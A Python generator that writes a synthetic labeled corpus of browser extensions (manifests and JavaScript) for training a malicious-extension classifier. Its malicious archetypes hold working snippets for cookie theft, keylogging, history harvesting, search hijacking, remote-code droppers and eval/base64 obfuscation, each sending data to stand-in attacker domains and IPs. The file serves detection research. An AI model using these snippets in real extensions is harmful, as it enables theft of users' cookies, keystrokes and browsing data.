"""
Generate a realistic *synthetic* labeled corpus of unpacked browser extensions.

Why synthetic? Real malicious-extension corpora are not freely redistributable.
This generator writes real manifest.json + JS files so the full pipeline
(extraction -> features -> model) runs end to end. Swap in a real corpus by
placing folders in data/raw_extensions/ and listing them in data/labels.csv.

Benign and malicious archetypes deliberately overlap (ad blockers use
webRequest + <all_urls>; some malware is minimal), and ~3% label noise is
injected, so the task is not trivially separable.
"""
from __future__ import annotations

import base64
import json
import random
import shutil

import pandas as pd

from .config import LABELS_CSV, RANDOM_STATE, RAW_DIR

rng = random.Random(RANDOM_STATE)

BENIGN_DOMAINS = ["api.github.com", "translate.googleapis.com", "api.openweathermap.org",
                  "cdn.jsdelivr.net", "api.notion.com", "easylist.to", "api.dictionaryapi.dev"]
BAD_DOMAINS = ["stats-collect.xyz", "cdn-update.top", "track-analytics.ru", "45.133.1.20",
               "push-notify.click", "search-redirect.pw", "185.220.101.4", "data-sync.tk"]


def _pick(seq, k_min, k_max):
    return rng.sample(seq, rng.randint(k_min, min(k_max, len(seq))))


def _filler(n):
    """Harmless UI/helper code so files look like real extensions."""
    snippets = [
        "function renderPopup(items){ const ul=document.getElementById('list'); items.forEach(i=>{const li=document.createElement('li'); li.textContent=i.title; ul.appendChild(li);}); }",
        "chrome.runtime.onInstalled.addListener(() => { console.log('installed'); });",
        "const settings = { theme: 'dark', enabled: true, version: '1.0.3' };",
        "function debounce(fn, ms){ let t; return (...a)=>{ clearTimeout(t); t=setTimeout(()=>fn(...a), ms); }; }",
        "document.addEventListener('DOMContentLoaded', () => { initOptionsPage(); });",
        "chrome.storage.sync.get(['prefs'], (r) => { applyPrefs(r.prefs || {}); });",
        "function formatDate(d){ return new Date(d).toLocaleDateString(); }",
    ]
    return "\n".join(rng.choice(snippets) for _ in range(n))


# ----------------------------------------------------------------------------- archetypes
def benign(kind):
    perms, hosts, js, cs = ["storage"], [], [_filler(rng.randint(5, 40))], []
    if kind == "adblocker":
        perms += ["declarativeNetRequest", "tabs", "webNavigation"] + _pick(["webRequest", "contextMenus"], 0, 2)
        hosts = ["<all_urls>"]
        cs = [{"matches": ["<all_urls>"], "js": ["content.js"], "run_at": "document_start", "all_frames": True}]
        js.append("fetch('https://easylist.to/easylist/easylist.txt').then(r=>r.text()).then(updateRules);")
        if rng.random() < .5:
            js.append("chrome.webRequest.onBeforeRequest.addListener(d=>({cancel: isAd(d.url)}), {urls:['<all_urls>']}, ['blocking']);")
    elif kind == "translator":
        perms += ["contextMenus", "activeTab"] + _pick(["scripting", "tabs"], 0, 2)
        js.append("fetch('https://translate.googleapis.com/translate_a/single?q='+encodeURIComponent(t), {method:'GET'});")
        if rng.random() < .4:
            js.append("chrome.scripting.executeScript({target:{tabId:tab.id}, func: showBubble});")
    elif kind == "theme":
        perms = _pick(["storage", "alarms"], 0, 1)
    elif kind == "notes":
        perms += ["contextMenus", "notifications"] + _pick(["identity", "unlimitedStorage"], 0, 2)
        js.append("fetch('https://api.notion.com/v1/pages', {method:'POST', body: JSON.stringify(note)});")
    elif kind == "password_manager":
        perms += ["tabs", "activeTab", "scripting", "clipboardWrite", "nativeMessaging"]
        hosts = ["<all_urls>"]
        cs = [{"matches": ["<all_urls>"], "js": ["fill.js"], "all_frames": True}]
        js.append("document.querySelectorAll('input[type=password]').forEach(autofill);")
        js.append("chrome.runtime.connectNative('com.vault.host');")
    elif kind == "dev_tool":
        perms += ["tabs", "debugger", "cookies"] + _pick(["webRequest", "history", "downloads"], 0, 2)
        hosts = ["http://localhost/*"]
        js.append("chrome.cookies.getAll({domain:'localhost'}, showCookies);")
        js.append("fetch('https://api.github.com/repos/'+repo);")
    elif kind == "shopping":
        perms += ["tabs", "activeTab", "notifications"]
        hosts = rng.choice([["*://*.amazon.com/*"], ["<all_urls>"]])
        cs = [{"matches": hosts, "js": ["price.js"]}]
        js.append("fetch('https://cdn.jsdelivr.net/gh/prices/data.json').then(r=>r.json());")
        js.append("el.innerHTML = '<span class=price-badge>'+p+'</span>';")
    # benign apps occasionally ship a minified/bundled lib
    if rng.random() < .25:
        js.append("var _m=" + json.dumps(base64.b64encode(rng.randbytes(120)).decode()) + ";")
    if rng.random() < .1:
        js.append("var fn = new Function('a','return a*2');")
    return perms, hosts, js, cs, {}


def malicious(kind):
    bad = _pick(BAD_DOMAINS, 1, 3)
    perms, hosts, js, cs, extra = ["storage"], ["<all_urls>"], [_filler(rng.randint(3, 25))], [], {}
    exfil = rng.choice([
        f"fetch('https://{bad[0]}/c', {{method:'POST', body: JSON.stringify(d)}});",
        f"navigator.sendBeacon('http://{bad[0]}/b', JSON.stringify(d));",
        f"new Image().src = 'http://{bad[0]}/p?d=' + btoa(JSON.stringify(d));",
        f"var x=new XMLHttpRequest(); x.open('POST','http://{bad[0]}/u'); x.send(JSON.stringify(d));",
        f"var ws = new WebSocket('wss://{bad[0]}/s'); ws.send(JSON.stringify(d));",
    ])
    if kind == "cookie_stealer":
        perms += ["cookies", "tabs"]
        js += ["chrome.cookies.getAll({}, function(d){ " + exfil + " });"]
    elif kind == "ad_injector":
        perms += ["tabs", "scripting", "webRequest"]
        cs = [{"matches": ["<all_urls>"], "js": ["inject.js"], "run_at": "document_start", "all_frames": True}]
        js += [f"document.body.insertAdjacentHTML('beforeend', '<iframe src=\"https://{bad[0]}/ad\"></iframe>');",
               "chrome.tabs.query({}, t => t.forEach(x => chrome.scripting.executeScript({target:{tabId:x.id}, files:['inject.js']})));"]
    elif kind == "search_hijacker":
        perms += ["tabs", "webRequest", "webRequestBlocking"] + _pick(["history", "management"], 0, 2)
        extra["chrome_settings_overrides"] = {"search_provider": {"search_url": f"https://{bad[0]}/q?s={{searchTerms}}"}}
        js += [f"chrome.webRequest.onBeforeRequest.addListener(d=>({{redirectUrl:'https://{bad[0]}/q?u='+d.url}}),{{urls:['*://*.bing.com/*','*://*.google.com/*']}},['blocking']);"]
        if rng.random() < .5:
            js.append("chrome.management.getAll(l => l.forEach(e => chrome.management.setEnabled(e.id, false)));")
    elif kind == "keylogger":
        cs = [{"matches": ["<all_urls>"], "js": ["k.js"], "all_frames": True}]
        js += ["var buf=''; document.addEventListener('keydown', e => { buf += e.key; if(buf.length>50){ var d=buf; buf=''; " + exfil + " } });",
               "document.querySelectorAll('input').forEach(i => i.addEventListener('change', ()=>{}));"]
    elif kind == "history_spy":
        perms += ["history", "tabs"] + _pick(["topSites", "bookmarks"], 0, 2)
        js += ["chrome.history.search({text:'', maxResults:10000}, function(d){ " + exfil + " });"]
    elif kind == "crypto_miner":
        perms += ["background"]
        js += [f"fetch('https://{bad[0]}/m.wasm').then(r=>r.arrayBuffer()).then(b=>WebAssembly.instantiate(b));"]
    elif kind == "minimal_dropper":   # low-signal malware: tiny permission set
        perms = ["storage"]; hosts = rng.choice([[], ["<all_urls>"]])
        js += [f"fetch('https://{bad[0]}/cfg').then(r=>r.text()).then(t=>{{ setTimeout(t, 5000); }});"]
    # Obfuscation / evasion shared by many families
    if rng.random() < .55:
        payload = base64.b64encode(rng.choice(js[1:] if len(js) > 1 else js).encode() * 2).decode()
        js.append(f"eval(atob('{payload}'));")
    if rng.random() < .35:
        js.append("var _0x=" + json.dumps("".join(f"\\x{b:02x}" for b in rng.randbytes(60))) + ";")
    if rng.random() < .3:
        extra["update_url"] = f"https://{bad[-1]}/update.xml"
    if rng.random() < .25:
        extra["content_security_policy"] = "script-src 'self' 'unsafe-eval'; object-src 'self'"
    return perms, hosts, js, cs, extra


BENIGN_KINDS = ["adblocker", "translator", "theme", "notes", "password_manager", "dev_tool", "shopping"]
MAL_KINDS = ["cookie_stealer", "ad_injector", "search_hijacker", "keylogger",
             "history_spy", "crypto_miner", "minimal_dropper"]


def write_extension(ext_id, perms, hosts, js_parts, cs, extra):
    folder = RAW_DIR / ext_id
    folder.mkdir(parents=True, exist_ok=True)
    mv = rng.choice([2, 3, 3])
    manifest = {"manifest_version": mv, "name": ext_id, "version": f"1.{rng.randint(0, 9)}.{rng.randint(0, 20)}"}
    if mv == 3:
        manifest["permissions"] = sorted(set(perms)); manifest["host_permissions"] = hosts
        manifest["background"] = {"service_worker": "background.js"}
    else:
        manifest["permissions"] = sorted(set(perms)) + hosts
        manifest["background"] = {"scripts": ["background.js"]}
    if cs:
        manifest["content_scripts"] = cs
    manifest.update(extra)
    (folder / "manifest.json").write_text(json.dumps(manifest, indent=2))
    # split code across background + content script(s)
    rng.shuffle(js_parts)
    cut = max(1, len(js_parts) // 2)
    (folder / "background.js").write_text("\n".join(js_parts[:cut]))
    (folder / "content.js").write_text("\n".join(js_parts[cut:]))


def generate(n_benign=1400, n_malicious=600, label_noise=0.03):
    if RAW_DIR.exists():
        shutil.rmtree(RAW_DIR)
    RAW_DIR.mkdir(parents=True)
    rows = []
    for i in range(n_benign + n_malicious):
        is_mal = i >= n_benign
        kind = rng.choice(MAL_KINDS if is_mal else BENIGN_KINDS)
        parts = malicious(kind) if is_mal else benign(kind)
        ext_id = f"ext_{i:05d}"
        write_extension(ext_id, *parts)
        label = int(is_mal)
        if rng.random() < label_noise:
            label = 1 - label
        rows.append({"extension_id": ext_id, "label": label, "family": kind})
    df = pd.DataFrame(rows).sample(frac=1, random_state=RANDOM_STATE)
    df.to_csv(LABELS_CSV, index=False)
    print(f"Generated {len(df)} extensions ({df.label.sum()} labeled malicious) -> {RAW_DIR}")
    return df


if __name__ == "__main__":
    generate()
